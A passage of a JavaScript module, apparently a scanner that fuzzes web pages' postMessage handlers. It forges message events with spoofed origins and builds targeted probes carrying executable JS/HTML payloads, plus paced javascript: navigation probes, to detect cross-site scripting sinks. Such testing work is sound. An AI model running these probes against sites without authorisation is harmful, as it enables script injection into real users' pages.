    'try{window.__mhReads=[];}catch(e){}' +
    'for(var i=0;i<A.length;i++){' +
    'for(var q=0;q<Q.length;q++){' +
    'window.__mhCapTag=A[i].t+(A[i].json?"#json":"");' +
    'try{window.dispatchEvent(new MessageEvent("message",{data:A[i].d,origin:Q[q],source:src}));}catch(e){}' +
    '}}' +
    'window.__mhCapTag="";' +
    'try{f.remove();}catch(e){}' +
    'return "ok";})()';
}

function probeReadsExpression() {
  return 'JSON.stringify(window.__mhReads||[])';
}

function probeSetListExpression(name, list) {
  return '(function(){window.__mh' + name + '=' + JSON.stringify(list || []) + ';' +
    'return (window.__mh' + name + '||[]).length;})()';
}

// Second pass: rebuild only the fields the handler actually read, with one
// executable/inert payload per style. These probes are tokens too, so sink and
// execution attribution reuses the normal token map.
function buildTargetedProbes(pathsByType, hints, jsonByType) {
  const probes = [];
  const tokens = [];
  const eq = (hints && hints.eq) || {};
  const SKIP_LAST = /^(replace|replaceAll|split|slice|substring|substr|charAt|indexOf|lastIndexOf|startsWith|endsWith|includes|match|matchAll|test|trim|trimStart|trimEnd|toLowerCase|toUpperCase|toString|valueOf|concat|padStart|padEnd|repeat|search|then|catch)$/i;

  const getPath = (root, parts) => {
    let cur = root;
    for (const k of parts) {
      if (!cur || typeof cur !== 'object') return undefined;
      cur = cur[k];
    }
    return cur;
  };

  for (const type of Object.keys(pathsByType || {})) {
    const paths = (pathsByType[type] || []).filter((p) => {
      if (!p || typeof p !== 'string') return false;
      if (p === 'type' || p === 'data' || p === 'payload') return false;
      const parts = p.split('.');
      if (!parts.length || parts.length > 5) return false;
      return !SKIP_LAST.test(parts[parts.length - 1]);
    }).slice(0, 24);
    if (!paths.length) continue;

    // Fields the page JSON.parse()d: the value at that path must be a JSON
    // string, not an object. Deepest first so nested documents are serialized
    // before their enclosing field.
    const jsonPrefixes = ((jsonByType && jsonByType[type]) || [])
      .filter((p) => p && typeof p === 'string' && p !== 'type' && p !== 'data' && p !== 'payload')
      .sort((a, b) => b.split('.').length - a.split('.').length)
      .slice(0, 8);

    for (const style of ['js', 'html']) {
      const tok = token();
      const fieldTok = makeFieldTokens(tok, type, 'external', tokens);
      tokens.push({ type: type, token: tok, channel: 'external', targeted: true });
      const obj = {};
      if (type && type !== 'generic') obj.type = type;
      for (const k of Object.keys(eq)) {
        if (k === 'type') continue;
        if (obj[k] == null) obj[k] = eq[k];
      }
      for (const k of Object.keys((hints && hints.num) || {})) {
        if (obj[k] == null) obj[k] = hints.num[k];
      }
      for (const p of paths) {
        const parts = p.split('.');
        const last = parts[parts.length - 1];
        let v;
        if (last === 'type' && type && type !== 'generic') v = type;
        else if (last !== 'type' && Object.prototype.hasOwnProperty.call(eq, last)) v = eq[last];
        else if (hints && hints.num && Object.prototype.hasOwnProperty.call(hints.num, last)) v = hints.num[last];
        else if (hints && hints.dispatchKey === last && hints.dispatchValues && hints.dispatchValues.length) v = hints.dispatchValues[0];
        else v = hintValue(last, style, fieldTok(p), null);
        setPath(obj, parts, v);
      }
      for (const prefix of jsonPrefixes) {
        const parts = prefix.split('.');
        const sub = getPath(obj, parts);
        if (!sub || typeof sub !== 'object') continue;
        // The nested document usually repeats the routing key; it must match
        // the literal the inner gate checks, not a payload canary.
        if (Object.prototype.hasOwnProperty.call(sub, 'type') && type && type !== 'generic') sub.type = type;
        forcePath(obj, parts, JSON.stringify(sub));
      }
      const json = JSON.stringify(obj);
      probes.push({ kind: 'targeted', type: type, style: style, channel: 'external', data: obj });
      probes.push({ kind: 'targeted-json', type: type, style: style, channel: 'external', data: json });
      probes.push({ kind: 'targeted-b64', type: type, style: style, channel: 'external', data: base64(json) });
    }
  }
  return { probes, tokens };
}

function probeSelfExpression() {
  return '(function(){try{var a=window.__mhSelf||[];' +
    // Handler runs in a later task, so the tag must survive the postMessage
    // call. It is cleared by probeCleanupExpression after token polling.
    'try{window.__mhCapTag="self";}catch(e){}' +
    'for(var i=0;i<a.length;i++){window.postMessage(a[i],"*");}}catch(e){}' +
    'return location.href;})()';
}

function probeCleanupExpression() {
  return '(function(){try{window.__mhFrame&&window.__mhFrame.remove();}catch(e){}' +
    'try{window.__mhCapTag="";}catch(e){}' +
    'try{window.__mhSrc=null;window.__mhNav=null;window.__mhLater=null;window.__mhSelf=null;}catch(e){}' +
    'return "ok";})()';
}

function probeExpression(probes, origins) {
  const isExternal = (p) => p.channel !== 'self' && p.phase !== 2;
  const ext = probes.filter((p) => isExternal(p) && !p.nav).map((p) => p.data);
  const nav = probes.filter((p) => isExternal(p) && p.nav).map((p) => p.data);
  const later = probes.filter((p) => p.channel !== 'self' && p.phase === 2).map((p) => p.data);
  const self = probes.filter((p) => p.channel === 'self').map((p) => p.data);
  const A = JSON.stringify(ext);
  const N = JSON.stringify(nav);
  const B = JSON.stringify(later);
  const S = JSON.stringify(self);
  const P = JSON.stringify(origins || []);
  return '(function(){' +
    'var D=' + A + ',N=' + N + ',E=' + B + ',S=' + S + ',P=' + P + ';' +
    'var O=location.origin;' +
    'var Q=P.slice();' +
    'if(Q.indexOf("http://mh-probe.test")<0)Q.push("http://mh-probe.test");' +
    'if(Q.indexOf(O)<0)Q.push(O);' +
    'var f=document.createElement("iframe");' +
    'try{f.setAttribute("sandbox","allow-scripts");f.style.display="none";document.documentElement.appendChild(f);}catch(e){}' +
    'var src=null;try{src=f.contentWindow;}catch(e){}' +
    'try{window.__mhxA=window.__mhxA||[];}catch(e){}' +
    'function send(d,o){' +
    'try{window.dispatchEvent(new MessageEvent("message",{data:d,origin:o,source:src}));}catch(e){}' +
    '}' +
    // Non-navigation probes can share tasks: no location assignment is queued.
    'try{window.__mhCapTag="probe";}catch(e){}' +
    'for(var i=0;i<D.length;i++){for(var q=0;q<Q.length;q++){send(D[i],Q[q]);}}' +
    'try{window.__mhCapTag="";}catch(e){}' +
    // Self-channel probes are independent of the navigation queue. Scheduling
    // them only after every nav step loses them when the tab is backgrounded
    // (timers throttle to ~1/s) or a nav probe replaces the document first.
    'try{setTimeout(function(){try{window.__mhCapTag="self";}catch(e){}' +
    'for(var j=0;j<S.length;j++){try{window.postMessage(S[j],"*");}catch(e){}}},120);}catch(e){}' +
    // Navigation-capable probes: one per task, paced so each javascript: URL
    // actually runs instead of being superseded by the next assignment.
    'var ni=0,qi=0;' +
    'function afterNav(){' +
    'for(var k=0;k<E.length;k++){for(var q2=0;q2<Q.length;q2++){send(E[k],Q[q2]);}}' +
    '}' +
    'function navStep(){' +
    'if(ni>=N.length){afterNav();return;}' +
    'if(qi>=Q.length){ni++;qi=0;setTimeout(navStep,10);return;}' +
    'send(N[ni],Q[qi]);qi++;' +
    'setTimeout(navStep,60);' +
    '}' +
    'setTimeout(navStep,30);' +
    'try{f.remove();}catch(e){}' +
    'return "ok";' +
    '})()';
}

module.exports = {
  buildProbes,
  buildTargetedProbes,
  probeExpression,
  probeInitExpression,
  probeDiscoveryExpression,
  probeReadsExpression,
  probeSetListExpression,
  probeDispatchExpression,
  probeSelfExpression,
  probeCleanupExpression,
  probeIsNav,
  typesFromScript,
  collectTypeCandidates,
  composeTypes,
  token
};
